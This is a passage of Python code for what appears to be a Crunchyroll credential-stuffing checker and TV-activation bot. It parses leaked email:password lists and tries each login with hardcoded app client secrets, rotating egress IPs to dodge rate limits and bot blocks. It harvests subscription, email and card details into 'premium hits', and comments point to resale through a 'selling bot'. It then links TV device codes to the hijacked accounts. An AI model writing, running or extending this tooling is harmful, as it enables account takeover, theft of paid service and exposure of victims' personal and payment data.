            if o.get("amount") not in (None, "") and (
                    o.get("cycle_duration") or o.get("cycleDuration")):
                e = dict(o)
                if not e.get("tier") and tier_hint:
                    e["tier"] = tier_hint
                entries.append(e)
            for k, v in o.items():
                walk(v, k if isinstance(v, (dict, list))
                     else tier_hint)
        elif isinstance(o, list):
            for v in o:
                walk(v, tier_hint)
    walk(body or {})
    def _norm(v):
        return re.sub(r"[^a-z0-9]", "", str(v or "").lower())

    def match(e, cyc):
        ec = e.get("cycle_duration") or e.get("cycleDuration")
        if cyc and ec != cyc:
            return False
        if sku and e.get("sku") and e["sku"] != sku:
            return False
        # Live tier is "Mega Fan"/"Fan", catalog tier "mega_fan"/
        # "fan" — compare normalized or store-billed price is lost.
        if tier and e.get("tier") and _norm(e["tier"]) != _norm(tier):
            return False
        return True
    out = {}
    hit = next((e for e in entries if match(e, cycle)), None)
    if hit is None and tier:
        # Store SKU (google/ios) differs from catalog SKU; tier+cycle
        # is the honest price match.
        saved = sku
        sku = None
        hit = next((e for e in entries if match(e, cycle)), None)
        sku = saved
    if hit:
        amt, cur = hit.get("amount"), (
            hit.get("currency_code") or hit.get("currencyCode"))
        if amt not in (None, "", 0, "0"):
            out["price_amount"] = amt
            out["currency"] = cur
            out["price"] = ("%s %s" % (amt, cur or "")).strip()
            out["price_source"] = "catalog"
    if cycle == "P1Y":
        monthly = next((e for e in entries if match(e, "P1M")), None)
        yearly_amt = out.get("price_amount")
        if yearly_amt:
            try:
                out["monthly_eq"] = "%.2f %s" % (
                    float(yearly_amt) / 12, out.get("currency") or "")
            except (TypeError, ValueError):
                pass
        if monthly and yearly_amt:
            try:
                m = float(monthly["amount"]) * 12
                if m > float(yearly_amt):
                    out["discount"] = "%d%%" % round(
                        (1 - float(yearly_amt) / m) * 100)
            except (TypeError, ValueError, ZeroDivisionError):
                pass
    return out

def _parse_multiprofile(body):
    out = {}
    if not isinstance(body, dict):
        return out
    names = [p["profile_name"]
             for p in (body.get("profiles")
                       or body.get("items") or [])
             if isinstance(p, dict) and p.get("profile_name")]
    if names:
        out["profiles"] = names
        out["profiles_count"] = len(names)
        out["profiles_list"] = ", ".join(names)
    return out


def _parse_devices(body):
    out = {}
    if not isinstance(body, dict):
        return out
    items = [d for d in (body.get("items") or [])
             if isinstance(d, dict)]
    if items:
        out["devices"] = items
        out["devices_count"] = len(items)
        names = [d.get("device_name") or d.get("device_type")
                 or d.get("client_id") for d in items]
        names = [str(n) for n in names if n]
        if names:
            out["devices_list"] = ", ".join(names)
    return out


def plan_from_capture(capture):
    """Plan tier from streams, falling back to sku/name, then to the
    cr_premium benefit. Returns "FREE" when nothing says premium."""
    streams = (capture or {}).get("streams")
    if streams is not None and str(streams) in PLAN_MAP:
        return PLAN_MAP[str(streams)]
    hay = "%s %s %s" % (capture.get("plan_sku") or "",
                        capture.get("plan_name") or "",
                        capture.get("plan_detail") or "")
    hay = hay.lower()
    if "ultimate" in hay:
        return "ULTIMATE FAN"
    if "mega" in hay:
        return "MEGA FAN"
    if "fanpack" in hay or "fan_pack" in hay or " fan " in hay:
        return "FAN"
    if "cr_premium" in (capture.get("benefits") or []):
        return "PREMIUM"
    return "FREE"


def auto_renew_from_capture(capture):
    """Auto-renew status from the product itself.

    is_cancelled=false + a monthly cycle means it renews monthly
    unless cancelled; is_cancelled=true means it will not renew.
    Returns None when the product says nothing.
    """
    cancelled = (capture or {}).get("is_cancelled")
    cycle = (capture or {}).get("cycle_duration") or ""
    if cancelled is True:
        return "OFF (cancelled)"
    if cancelled is False:
        if cycle == "P1M":
            return "ON (monthly, renews unless cancelled)"
        if cycle:
            return "ON (cycle %s, renews unless cancelled)" % cycle
        return "ON (renews unless cancelled)"
    return None


_VENDOR_LABELS = {
    "google-play": "Google Play", "googleplay": "Google Play",
    "itunes": "Apple iTunes", "ios": "Apple iTunes",
    "amazon": "Amazon",
    "crunchyroll (direct)": "Crunchyroll (direct)",
    "cr": "Crunchyroll (direct)",
}


def _enrich_capture(capture):
    """Derive display fields from data already captured (2026-12-15
    seller hits file had Discount/AdFree/Entitlements/Vendor/
    BilledVia/Username/PlanType/License/Region dash 10/10 while
    benefits/payment_source/tier/profile were present). Derived
    only, never invented: phone etc. stay absent when API omits."""
    bens = capture.get("benefits") or []
    if bens:
        capture.setdefault("entitlements",
                           capture.get("benefits_list")
                           or ", ".join(bens))
        if capture.get("ad_free") is None:
            capture["ad_free"] = "no_ads" in bens
        for b in bens:
            m = re.match(r"annual_discount\.percent_(\d+)", str(b))
            if m and not capture.get("discount"):
                capture["discount"] = "%s%%" % m.group(1)
    src = str(capture.get("payment_source") or "").strip()
    if src:
        vendor = _VENDOR_LABELS.get(src.lower(), src)
        capture.setdefault("vendor", vendor)
        capture.setdefault("billed_via", vendor)
        if not capture.get("payment_status"):
            capture["payment_status"] = (
                "direct" if "direct" in vendor.lower()
                else "store-billed (%s)" % vendor)
        if not capture.get("invoice_status"):
            capture["invoice_status"] = (
                "direct billing" if "direct" in vendor.lower()
                else "store-billed (%s)" % vendor)
    if capture.get("profile_name"):
        capture.setdefault("username", capture["profile_name"])
    if capture.get("tier") or capture.get("plan"):
        capture.setdefault("plan_type",
                           capture.get("tier") or capture.get("plan"))
    lic = capture.get("subscription") or capture.get("plan")
    if lic:
        status = capture.get("subscription_status")
        capture.setdefault(
            "license", "%s%s" % (lic, " (%s)" % status if status
                                 else ""))
    if capture.get("country"):
        capture.setdefault("region", capture["country"])
    amt = capture.get("price_amount")
    if amt and not capture.get("monthly_eq"):
        try:
            amt = float(amt)
            if capture.get("cycle_duration") == "P1Y":
                capture["monthly_eq"] = "%.2f %s" % (
                    amt / 12, capture.get("currency") or "")
            elif capture.get("cycle_duration") == "P1M":
                capture["monthly_eq"] = "%.2f %s" % (
                    amt, capture.get("currency") or "")
        except (TypeError, ValueError):
            pass
    if capture.get("cycle_duration") == "P1M" and \
            not capture.get("discount"):
        capture["discount"] = "0% (monthly)"
    return capture


def _fetch_capture_with_token(token, cookies, tok, http):
    """Full capture from a Bearer token (cookie- or password-grant).

    me is the liveness gate; profile/multiprofile/products/
    benefits/subs/subs-v4/devices are best-effort — a 403/404
    leaves the field "—" instead of failing the check.
    Returns (capture, me_resp).
    """
    capture = crunchy_capture(cookies)
    headers = _api_headers(token, cookies)

    def _parallel(calls):
        out = {}
        with concurrent.futures.ThreadPoolExecutor(
                max_workers=max(1, len(calls))) as pool:
            futs = {pool.submit(http, "GET", url, headers=headers,
                                cookies=cookies): key
                    for key, url in calls.items()}
            for fut in concurrent.futures.as_completed(futs):
                try:
                    out[futs[fut]] = fut.result()
                except Exception:
                    out[futs[fut]] = {"status": None, "json": None,
                                      "text": "", "error": "failed"}
        return out

    # Round 1 in parallel (was me -> profile sequential):
    # me/profile/multiprofile + subs-v4 keyed by profile_id.
    pid = tok.get("profile_id")
    round1 = {"me": me_url(), "profile": profile_url(),
              "multiprofile": multiprofile_url()}
    if pid:
        round1["subs_v4"] = subs_v4_url(pid)
    results = _parallel(round1)
    me_resp = results.get("me") or {}
    prof_resp = results.get("profile") or {}
    if me_resp.get("status") == 200:
        capture.update(_parse_me(me_resp.get("json") or {}))
    if prof_resp.get("status") == 200:
        capture.update(_parse_profile(prof_resp.get("json") or {}))
    if not capture.get("account_id") and tok.get("account_id"):
        capture["account_id"] = tok["account_id"]
    if tok.get("country") and not capture.get("country"):
        capture["country"] = tok["country"]
    ext = capture.get("external_id")
    aid = capture.get("account_id")
    calls = {}
    if ext:
        calls["products"] = products_url(ext)
        calls["benefits"] = benefits_url(ext)
        calls["subs"] = subs_detail_url(ext)
    if aid:
        calls["devices"] = devices_url(aid)
        if aid != pid:
            # Selling-bot route: subs-v4 keyed by account_id.
            calls["subs_v4_acc"] = subs_v4_url(aid)
    if calls:
        results.update(_parallel(calls))
    parsers = {"products": _parse_products,
               "benefits": _parse_benefits,
               "subs": _parse_subs_detail,
               "multiprofile": _parse_multiprofile,
               "devices": _parse_devices}
    for key, parser in parsers.items():
        resp = results.get(key) or {}
        if resp.get("status") == 200:
            capture.update(parser(resp.get("json") or {}))
    for key in ("subs_v4", "subs_v4_acc"):
        resp = results.get(key) or {}
        if resp.get("status") == 200:
            parsed = _parse_subs_v4(resp.get("json") or {})
            for k, v in parsed.items():
                if v not in (None, "", [], {}) and capture.get(k) \
                        in (None, "", [], {}):
                    capture[k] = v
    # Price catalog fallback (store-billed subs report no price);
    # also for yearly discount/monthly-eq when price is known.
    if capture.get("country") and (
            not capture.get("price") or (
                capture.get("cycle_duration") == "P1Y"
                and not capture.get("discount"))):
        try:
            cresp = http("GET", catalog_url(capture["country"]),
                         headers=headers, cookies=cookies)
            if cresp.get("status") == 200:
                for k, v in _parse_catalog(
                        cresp.get("json") or {},
                        tier=capture.get("tier"),
                        cycle=capture.get("cycle_duration"),
                        sku=capture.get("plan_sku")).items():
                    if v and not capture.get(k):
                        capture[k] = v
        except Exception:
            pass
    if capture.get("next_billing") and not capture.get("expiry"):
        capture["expiry"] = capture["next_billing"]
    capture["days_left"] = sc.days_left(capture.get("next_billing"))
    capture["cycle"] = {"P1M": "Monthly", "P1Y": "Yearly",
                        "P3M": "3 Months", "P6M": "6 Months",
                        "P1W": "Weekly"}.get(
        capture.get("cycle_duration"), capture.get("cycle_duration"))
    if capture.get("benefits"):
        capture["benefits_list"] = ", ".join(capture["benefits"])
    if not capture.get("streams"):
        hay = ("%s %s" % (capture.get("tier") or "",
                          capture.get("plan_sku") or "")).lower()
        capture["streams"] = ("6" if "ultimate" in hay else
                              "4" if ("mega" in hay or "fan_pack" in hay
                                      or "fanpack" in hay) else
                              "1" if capture.get("plan_sku") else None)
    if not capture.get("plan_detail") and capture.get("plan_sku"):
        capture["plan_detail"] = capture["plan_sku"]
    if not capture.get("payment_source"):
        src = str(capture.get("plan_source") or "").lower()
        sku = str(capture.get("plan_sku") or "").lower()
        capture["payment_source"] = (
            "google-play" if "google" in sku else
            "itunes" if ("ios" in sku or "itunes" in sku) else
            "amazon" if "amazon" in sku else
            "Crunchyroll (direct)" if src == "cr" or
            capture.get("payment_method") else None)
    if capture.get("price_amount") and capture.get(
            "cycle_duration") == "P1Y" and not capture.get("monthly_eq"):
        try:
            capture["monthly_eq"] = "%.2f %s" % (
                float(capture["price_amount"]) / 12,
                capture.get("currency") or "")
        except (TypeError, ValueError):
            pass
    capture["plan"] = plan_from_capture(capture)
    capture["is_premium"] = capture["plan"] != "FREE"
    capture["auto_renew"] = auto_renew_from_capture(capture)
    if capture["is_premium"]:
        capture["subscription"] = "%s%s" % (
            capture["plan"],
            (" (%s)" % capture["cycle_duration"])
            if capture.get("cycle_duration") else "")
    if capture.get("email"):
        capture["status"] = "logged-in session"
        capture["email_masked"] = sc.mask_email(capture["email"])
    _enrich_capture(capture)
    capture["checked_at"] = sc.checked_at()
    return capture, me_resp


def fetch_crunchy_capture(cookies, http_fn=None):
    """Full capture via the etp_rt cookie exchange.

    Returns (capture, token_info, me_resp). The access token is
    returned in token_info for the activation call only and must
    be treated as transient.
    """
    capture = crunchy_capture(cookies)
    http = http_fn or _default_http
    if http_fn is None:
        _http_local.egress = _next_egress()
    tok = exchange_token(cookies, http_fn=http)
    if not tok.get("ok"):
        capture["status"] = None
        return capture, tok, {"status": None, "json": None, "text": "",
                              "error": tok.get("detail")}
    capture, me_resp = _fetch_capture_with_token(
        tok["token"], cookies, tok, http)
    capture["login_method"] = "cookie (etp_rt)"
    return capture, tok, me_resp

def check_crunchy_session(cookies, http_fn=None):
    """Is this Crunchyroll session usable by the API?

    Token exchange + full capture. Returns {"alive", "detail",
    "capture", "token"} — token is the transient access token for
    the activation call (None when the session is dead). A cookie
    the exchange rejects is NOT alive: it can never link a TV.
    """
    try:
        capture, tok, me_resp = fetch_crunchy_capture(
            cookies, http_fn=http_fn)
    except Exception as exc:  # noqa: BLE001
        return {"alive": False,
                "detail": "session check failed: %s"
                          % type(exc).__name__,
                "capture": crunchy_capture(cookies), "token": None}
    if not tok.get("ok"):
        return {"alive": False, "detail": tok.get("detail") or "no token",
                "capture": capture, "token": None}
    if me_resp.get("error"):
        return {"alive": False,
                "detail": "session check failed: %s" % me_resp["error"],
                "capture": capture, "token": None}
    if me_resp.get("status") == 200:
        return {"alive": True, "detail": "session alive",
                "capture": capture, "token": tok.get("token")}
    return {"alive": False,
            "detail": "session check returned HTTP %s"
                      % me_resp.get("status"),
            "capture": capture, "token": None}


# ------------------------------------------------------------- mail:pass
# Password-grant login (beta-api). Public app clients, active
# client first — same route/shape proven in the selling bot
# (2026-12-10 dummy probe -> invalid_credentials = wrong_password,
# no captcha). One attempt per client; wrong_password and
# rate_limited stop immediately (never burn retries). Credentials
# go direct / CHECKER_PROXY only (proxyconf session), never the
# free-proxy pool. Passwords/tokens are never printed or logged;
# mail:pass appears only in premium-hit blocks of results/ZIP.

_PASSWORD_CLIENTS = [
    # Active password-grant client (probed 2026-12-10: dummy creds
    # -> invalid_credentials, not client_inactive).
    "Basic " + base64.b64encode(
        b"xunihvedbt3mbisuhevt:1kIS5dyTvjE0_rqaA3YeAh0bUXUmxW11"
    ).decode(),
    "Basic " + base64.b64encode(
        b"noaihdevm_6iyg0a8l0q:").decode(),
    "Basic " + base64.b64encode(
        b"t-kdgp2h8c3jub8fn0fq:yfLDfMfrYvKXh4JXS1LEI2cCqu1v5Wan"
    ).decode(),
]

_EMAIL_RE = re.compile(r"^[^@\s:]+@[^@\s:]+$")


def parse_crunchy_accounts_detailed(data, cap=BULK_CAP):
    """Parse mail:pass lines: email:password (password may contain
    colons), email|password, email : password, or email password.
    Dedupes by email, caps, counts skipped/duplicates/capped."""
    if isinstance(data, (bytes, bytearray)):
        text = bytes(data).decode("utf-8", errors="replace")
    else:
        text = data or ""
    out, seen = [], set()
    skipped = duplicates = capped = lines = 0
    for line in text.splitlines():
        if not line.strip():
            continue
        lines += 1
        acc = sc.parse_line(line)
        if not acc:
            # Space-separated fallback: "email password".
            parts = line.strip().split(None, 1)
            if len(parts) == 2 and _EMAIL_RE.match(parts[0]) \
                    and parts[1].strip():
                acc = {"email": parts[0].strip(),
                       "password": parts[1].strip()}
        if not acc:
            skipped += 1
            continue
        key = acc["email"].lower()
        if key in seen:
            duplicates += 1
            continue
        seen.add(key)
        if len(out) >= cap:
            capped += 1
            continue
        out.append(acc)
    return {"accounts": out, "skipped": skipped,
            "duplicates": duplicates, "capped": capped,
            "lines": lines, "cap": cap}


def _classify_auth(status, body):
    code = str((body or {}).get("code") or "")
    err = str((body or {}).get("error") or "")
    blob = (code + " " + err).lower()
    if "captcha" in blob:
        return "captcha"
    if "client_inactive" in blob or "invalid_client" in blob:
        return "client_inactive"
    if "unsupported_grant" in blob:
        return "grant_unsupported"
    if "force_password_reset" in blob:
        return "password_reset_required"
    if status == 429 or "rate" in blob and "limit" in blob:
        return "rate_limited"
    if status == 401 and ("invalid_credentials" in blob
                          or "invalid_grant" in blob
                          or "credential" in blob
                          or "password" in blob):
        return "wrong_password"
    if status == 403:
        return "bot_blocked"
    return "login_rejected"


def _password_headers(auth):
    return {
        "User-Agent": USER_AGENT,
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "en-US,en;q=0.9",
        "Content-Type": "application/x-www-form-urlencoded",
        "Authorization": auth,
        "Origin": ORIGIN,
        "Referer": REFERER,
        "ETP-Anonymous-Id": str(uuid.uuid4()),
    }


def _login_once(email, password, http_fn=None):
    """Password-grant login. Returns token_info dict:
    {ok, token, refresh_token, account_id, profile_id, country,
    expires_in, verdict, detail}. Token values are transient —
    callers must never print/log/persist them beyond the in-memory
    TV pool."""
    http = http_fn or _default_http
    last = "login_rejected"
    for auth in _PASSWORD_CLIENTS:
        resp = http("POST", TOKEN_URL,
                    headers=_password_headers(auth),
                    data={"grant_type": "password",
                          "username": email,
                          "password": password,
                          "scope": "offline_access",
                          "device_id": str(uuid.uuid4()),
                          "device_name": "SM-G935F",
                          "device_type": "samsung SM-G935F"},
                    cookies={}, is_json=False)
        if resp.get("error"):
            return {"ok": False, "token": None,
                    "refresh_token": None, "account_id": None,
                    "profile_id": None, "country": None,
                    "expires_in": None, "verdict": "network",
                    "detail": "login failed: %s" % resp["error"]}
        body = resp.get("json") or {}
        if resp.get("status") == 200 and body.get("access_token"):
            return {"ok": True, "token": body["access_token"],
                    "refresh_token": body.get("refresh_token"),
                    "account_id": body.get("account_id"),
                    "profile_id": body.get("profile_id"),
                    "country": body.get("country"),
                    "expires_in": body.get("expires_in"),
                    "verdict": "alive", "detail": "login ok"}
        last = _classify_auth(resp.get("status"), body)
        if last in ("wrong_password", "rate_limited", "captcha",
                    "password_reset_required", "bot_blocked"):
            break
        # client_inactive / grant_unsupported / login_rejected:
        # try the next public client once.
    details = {
        "wrong_password": "email/password rejected",
        "rate_limited": "rate-limited — wait before retrying",
        "captcha": "captcha demanded — password NOT proven wrong",
        "password_reset_required":
            "Crunchyroll demands a password reset for this account",
        "bot_blocked": "bot filter blocked the login (HTTP 403) — "
                       "password NOT tested",
        "client_inactive": "password-grant client inactive",
        "grant_unsupported": "password grant unsupported",
        "login_rejected": "login rejected",
    }
    return {"ok": False, "token": None, "refresh_token": None,
            "account_id": None, "profile_id": None, "country": None,
            "expires_in": None, "verdict": last,
            "detail": details.get(last, last)}


def login_crunchy_account(email, password, http_fn=None):
    """Login with egress affinity + one retry on another egress
    for network/rate-limit (password not proven wrong there).
    Capture calls in this thread reuse the winning egress."""
    if http_fn is not None:
        return _login_once(email, password, http_fn=http_fn)
    egress = _next_egress()
    for attempt in range(3):
        _http_local.egress = egress
        _pace_login(egress)
        result = _login_once(email, password)
        if result.get("ok") or result.get("verdict") not in (
                "network", "rate_limited", "bot_blocked"):
            return result
        _bench_egress(egress, 60 if result.get("verdict")
                      == "rate_limited" else 30)
        egress = _next_egress(exclude=egress)
    return result


def _fail_result(verdict, detail, email=None):
    capture = crunchy_capture({})
    capture["email"] = email
    capture["email_masked"] = sc.mask_email(email)
    capture["checked_at"] = sc.checked_at()
    capture["login_method"] = "mail:pass"
    return {"alive": False, "verdict": verdict, "detail": detail,
            "capture": capture, "token": None,
            "refresh_token": None}


def check_crunchy_account(email, password, http_fn=None):
    """Check one mail:pass account: login + full capture.

    Returns {alive, verdict, detail, capture, token,
    refresh_token}. capture.is_premium drives the premium-only
    rule; free accounts are alive but never filed/loaded."""
    http = http_fn or _default_http
    try:
        # Pass http_fn through UNCHANGED: None enables egress
        # rotation in login_crunchy_account. Passing _default_http
        # here bypassed rotation entirely (2026-12-15 root cause:
        # every login on the single direct IP, 19/min + cooling,
        # zero crunchy traffic on 18081-18085). Capture reuses
        # the winning egress via thread-local.
        tok = login_crunchy_account(email, password,
                                    http_fn=http_fn)
    except Exception as exc:  # noqa: BLE001
        return _fail_result("network",
                            "check failed: %s"
                            % type(exc).__name__, email)
    if not tok.get("ok"):
        return _fail_result(tok.get("verdict") or "login_rejected",
                            tok.get("detail") or "login failed",
                            email)
    capture, me_resp = _fetch_capture_with_token(
        tok["token"], {}, tok, http)
    capture["login_method"] = "mail:pass"
    if not capture.get("email"):
        capture["email"] = email
        capture["email_masked"] = sc.mask_email(email)
    if me_resp.get("status") != 200:
        return _fail_result(
            "capture_failed",
            "login ok but capture failed (HTTP %s)"
            % me_resp.get("status"), email)
    return {"alive": True, "verdict": "alive",
            "detail": "login ok", "capture": capture,
            "token": tok.get("token"),
            "refresh_token": tok.get("refresh_token")}


def check_crunchy_cookies(cookies, source_name="", http_fn=None):
    """Cookie-session check in the bulk result shape."""
    session = check_crunchy_session(cookies, http_fn=http_fn)
    capture = session.get("capture") or {}
    return {"alive": bool(session.get("alive")),
            "verdict": "alive" if session.get("alive")
                       else "session_expired",
            "detail": session.get("detail") or "",
            "capture": capture, "token": session.get("token"),
            "refresh_token": None, "cookies": dict(cookies or {})}


def refresh_crunchy_token(refresh_token, http_fn=None):
    """Exchange a refresh token for a fresh access token."""
    http = http_fn or _default_http
    for auth in _PASSWORD_CLIENTS:
        resp = http("POST", TOKEN_URL,
                    headers=_password_headers(auth),
                    data={"grant_type": "refresh_token",
                          "refresh_token": refresh_token,
                          "scope": "offline_access",
                          "device_id": str(uuid.uuid4()),
                          "device_type": "samsung SM-G935F"},
                    cookies={}, is_json=False)
        body = resp.get("json") or {}
        if resp.get("status") == 200 and body.get("access_token"):
            return {"ok": True, "token": body["access_token"],
                    "refresh_token": body.get("refresh_token")
                                     or refresh_token,
                    "account_id": body.get("account_id"),
                    "profile_id": body.get("profile_id"),
                    "country": body.get("country"),
                    "detail": "token ok"}
        verdict = _classify_auth(resp.get("status"), body)
        if verdict not in ("client_inactive", "grant_unsupported",
                           "login_rejected"):
            break
    return {"ok": False, "token": None, "refresh_token": None,
            "account_id": None, "profile_id": None, "country": None,
            "detail": "refresh token expired or invalid"}


def try_one_token_account(account, code, http_fn=None):
    """Try the TV code on ONE mail:pass-loaded account.

    Refreshes the access token first when a refresh token is held
    (access tokens live ~5 min); falls back to the stored access
    token. Success ONLY on HTTP 200 from /auth/v1/device."""
    http = http_fn or _default_http
    capture = dict((account or {}).get("capture") or {})
    token = (account or {}).get("token")
    refresh = (account or {}).get("refresh_token")
    if refresh:
        tok = refresh_crunchy_token(refresh, http_fn=http)
        if tok.get("ok"):
            token = tok["token"]
            account["token"] = token
            if tok.get("refresh_token"):
                account["refresh_token"] = tok["refresh_token"]
        elif not token:
            return {"ok": False, "verdict": "bad_cookie",
                    "detail": tok.get("detail")
                              or "session expired",
                    "account": capture}
    if not token:
        return {"ok": False, "verdict": "bad_cookie",
                "detail": "no session token loaded",
                "account": capture}
    try:
        resp = http("POST", DEVICE_URL,
                    headers=_api_headers(token, {}),
                    data={"user_code": code}, cookies={},
                    is_json=True)
    except Exception as exc:  # noqa: BLE001
        return {"ok": False, "verdict": "failed",
                "detail": "activation failed: %s"
                          % type(exc).__name__,
                "account": capture}
    verdict, detail = classify_activate(resp)
    return {"ok": verdict == "success", "verdict": verdict,
            "detail": detail, "account": capture}


def _account_strength(account):
    cap = (account or {}).get("capture") or {}
    try:
        streams = int(cap.get("streams") or 0)
    except (TypeError, ValueError):
        streams = 0
    return (1 if cap.get("is_premium") else 0, streams)



# ---------------------------------------------------------------- activate
def classify_activate(resp):
    """Verdict for one POST /auth/v1/device call.

    Returns (verdict, detail) with verdict in {"success",
    "invalid_code", "failed"}. Success is ONLY HTTP 200. The error
    body code decides the rest; a code the TV already consumed (or
    that expired) comes back as user_code_activation_failure.
    """
    if resp.get("error"):
        return "failed", "request failed: %s" % resp["error"]
    status = resp.get("status")
    body = resp.get("json") or {}
    code = body.get("code") or "" if isinstance(body, dict) else ""
    if status == 200:
        return "success", "TV linked"
    if "user_code_activation_failure" in code or "forbidden" in code:
        return ("invalid_code",
                "code invalid or expired (%s)" % code)
    if "not_found" in code:
        return "invalid_code", "code not found (%s)" % code
    if "data_validation_error" in code:
        return ("failed",
                "code rejected as malformed (%s) — check every "
                "character against the TV screen" % code)
    if code:
        return "failed", "activation failed (%s)" % code
    return "failed", "activation failed (HTTP %s)" % status


def try_one_account(cookies, code, http_fn=None):
    """Try the TV code on ONE Crunchyroll account.

    Returns {"ok", "verdict", "detail", "account"} where account is
    the capture dict. Flow: session check first — a dead cookie is
    reported, not retried, and the code is never sent on it — then
    POST /auth/v1/device. Success ONLY on HTTP 200. ``http_fn`` is
    injectable for tests (default: real HTTP).
    """
    http = http_fn or _default_http
    session = check_crunchy_session(cookies, http_fn=http)
    account = dict(session.get("capture") or {})
    if not session.get("alive"):
        detail = session.get("detail") or "session dead"
        verdict = ("bad_cookie"
                   if any(w in detail.lower()
                          for w in ("expired", "invalid", "missing"))
                   else "failed")
        return {"ok": False, "verdict": verdict, "detail": detail,
                "account": account}
    token = session.get("token")
    try:
        resp = http("POST", DEVICE_URL,
                    headers=_api_headers(token, cookies),
                    data={"user_code": code}, cookies=cookies,
                    is_json=True)
    except Exception as exc:  # noqa: BLE001
        return {"ok": False, "verdict": "failed",
                "detail": "activation failed: %s"
                          % type(exc).__name__,
                "account": account}
    verdict, detail = classify_activate(resp)
    return {"ok": verdict == "success", "verdict": verdict,
            "detail": detail, "account": account}


def try_crunchytv_login(code, accounts, progress_cb=None, attempt_fn=None,
                        max_accounts=MAX_ACCOUNTS_PER_CODE):
    """Try the TV code on the loaded Crunchyroll accounts, one by one.

    ``accounts`` is a list of {"cookies": {...}, "capture": {...}}.
    Stops at the first success — the code is consumed by it.
    ``progress_cb`` is called as ``progress_cb(tried, total, label)``
    before each attempt. ``attempt_fn`` is the per-account try
    (default: try_one_account); injectable so tests can use a fake.

    Returns {"ok", "verdict", "account", "tried", "total",
    "last_detail"} where verdict is "success" | "invalid_code" |
    "bad_cookie" | "failed" | "no_accounts".
    """
    accounts = list(accounts or [])[:max_accounts]
    total = len(accounts)
    if total == 0:
        return {"ok": False, "verdict": "no_accounts", "account": None,
                "tried": 0, "total": 0,
                "last_detail": "no valid accounts loaded"}
    attempt = attempt_fn or try_one_account
    tried = 0
    last_detail = ""
    saw_invalid = 0
    saw_bad_cookie = 0
    for acc in accounts:
        tried += 1
        capture = acc.get("capture") or {}
        label = (capture.get("email") or capture.get("account_id")
                 or "account %d" % tried)
        if progress_cb is not None:
            try:
                progress_cb(tried, total, label)
            except Exception:
                pass
        if attempt_fn is None and not (
                acc.get("cookies") or {}).get("etp_rt") and (
                acc.get("token") or acc.get("refresh_token")):
            # Premium mail:pass hit: activate with its token.
            res = try_one_token_account(acc, code)
        else:
            res = attempt(acc.get("cookies") or {}, code)
        last_detail = res.get("detail") or ""
        if res.get("ok"):
            merged = dict(capture or {})
            merged.update(res.get("account") or {})
            return {"ok": True, "verdict": "success",
                    "account": merged,
                    "tried": tried, "total": total,
                    "last_detail": last_detail}
        if res.get("verdict") == "invalid_code":
            saw_invalid += 1
        elif res.get("verdict") == "bad_cookie":
            saw_bad_cookie += 1
    if saw_invalid == tried:
        verdict = "invalid_code"
    elif saw_bad_cookie == tried:
        verdict = "bad_cookie"
    else:
        verdict = "failed"
    return {"ok": False, "verdict": verdict, "account": None,
            "tried": tried, "total": total,
            "last_detail": last_detail}


# ---------------------------------------------------------------- format
def _fmt(value, default="—"):
    if value is None or value == "":
        return default
    return str(value).encode("utf-8", errors="replace").decode("utf-8")


def format_crunchy_progress(tried, total, label):
    """Progress text for the Crunchyroll TV login (edited in place,
    HTML). Animated bar + percentage, a spinner frame that changes
    with ``tried``, and the account being tried."""
    return ("<b>%s Crunchyroll TV Login</b>\n"
            "%s\n"
            "%s Trying account %d/%d\n"
            "👤 %s"
            % (uiformat.pe("fire", "📺"),
               uiformat.progress_bar(tried, total),
               uiformat.spinner(tried), tried, total,
               uiformat.safe(label)))


def format_crunchy_success(account, tried):
    """Success reply: which account linked the TV, full capture (HTML).

    Every field the account exposes, "—" for anything not exposed.
    The raw cookie/token is NEVER printed here. Next billing stays
    "—" when the API exposes none: subs v4 returns 403 and the
    subs-detail renewal date is the zero date — that is the API's
    answer, not a missing fetch. Payment stays "—" for the same
    reason: both payment-methods routes return 404, and the
    subscription is billed via iTunes, so no card is on file with
    Crunchyroll at all.
    """
    account = account or {}
    benefits = account.get("benefits") or []
    rows = [
        ("Email", _fmt(account.get("email"))),
        ("Profile", _fmt(account.get("profile_name"))),
        ("Profile Type", _fmt(account.get("profile_type"))),
        ("Plan", _fmt(account.get("plan"))),
        ("Plan SKU", _fmt(account.get("plan_sku"))),
        ("Plan Detail", _fmt(account.get("plan_detail"))),
        ("Streams", _fmt(account.get("streams"))),
        ("Country", _fmt(account.get("country"))),
        ("Subscription", _fmt(account.get("subscription"))),
        ("Account ID", _fmt(account.get("account_id"))),
        ("External ID", _fmt(account.get("external_id"))),
        ("Status", _fmt(account.get("status"))),
        ("Email Verified", _fmt(account.get("email_verified"))),
        ("Phone", _fmt(account.get("phone"))),
        ("Member Since", _fmt(account.get("member_since"))),
        ("Effective Date", _fmt(account.get("effective_date"))),
        ("Next Billing", _fmt(account.get("next_billing"))),
        ("Auto-Renew", _fmt(account.get("auto_renew"))),
        ("Payment", _payment_line(account)),
        ("Payment Method", _fmt(account.get("payment_method"))),
        ("Card Brand", _fmt(account.get("card_brand"))),
        ("Card Last4", _fmt(account.get("card_last4"))),
        ("PayPal", _fmt(account.get("paypal"))),
        ("Pix", _fmt(account.get("pix"))),
        ("UPI", _fmt(account.get("upi"))),
        ("Price", _fmt(account.get("price"))),
        ("Cycle", _fmt(account.get("cycle"))),
        ("Days Left", _fmt(account.get("days_left"))),
        ("Subscribable", _fmt(account.get("subscribable"))),
        ("Maturity Rating", _fmt(account.get("maturity_rating"))),
    ]
    if benefits:
        rows.append(("Benefits (%d)" % len(benefits),
                     ", ".join(benefits)))
    footer = None
    if not account.get("next_billing"):
        footer = ("ℹ️ Crunchyroll doesn't expose the next renewal "
                  "date via its API (the subscriptions endpoint "
                  "returns 403) — the plan renews monthly unless "
                  "cancelled, so no date is shown rather than an "
                  "invented one.\n"
                  "Tried %d account(s) — this one worked." % tried)
    else:
        footer = "Tried %d account(s) — this one worked." % tried
    return uiformat.capture_card(
        "Crunchyroll TV logged in!",
        [{"header": "Account", "rows": rows,
          "slot": "user", "fallback": "👤"}],
        footer=footer, title_slot="crunchy", title_fallback="🔥")


def _payment_line(account):
    """Payment line: brand+last4 / PayPal / Pix / UPI when exposed,
    else billing source. Never invents card details."""
    account = account or {}
    if account.get("card_last4"):
        return "%s •••• %s" % (
            _fmt(account.get("card_brand"), "Card"),
            account["card_last4"])
    if account.get("paypal"):
        return "PayPal %s" % account["paypal"]
    if account.get("pix"):
        return "Pix %s" % account["pix"]
    if account.get("upi"):
        return "UPI %s" % account["upi"]
    pay = account.get("payment") or {}
    if pay.get("last4"):
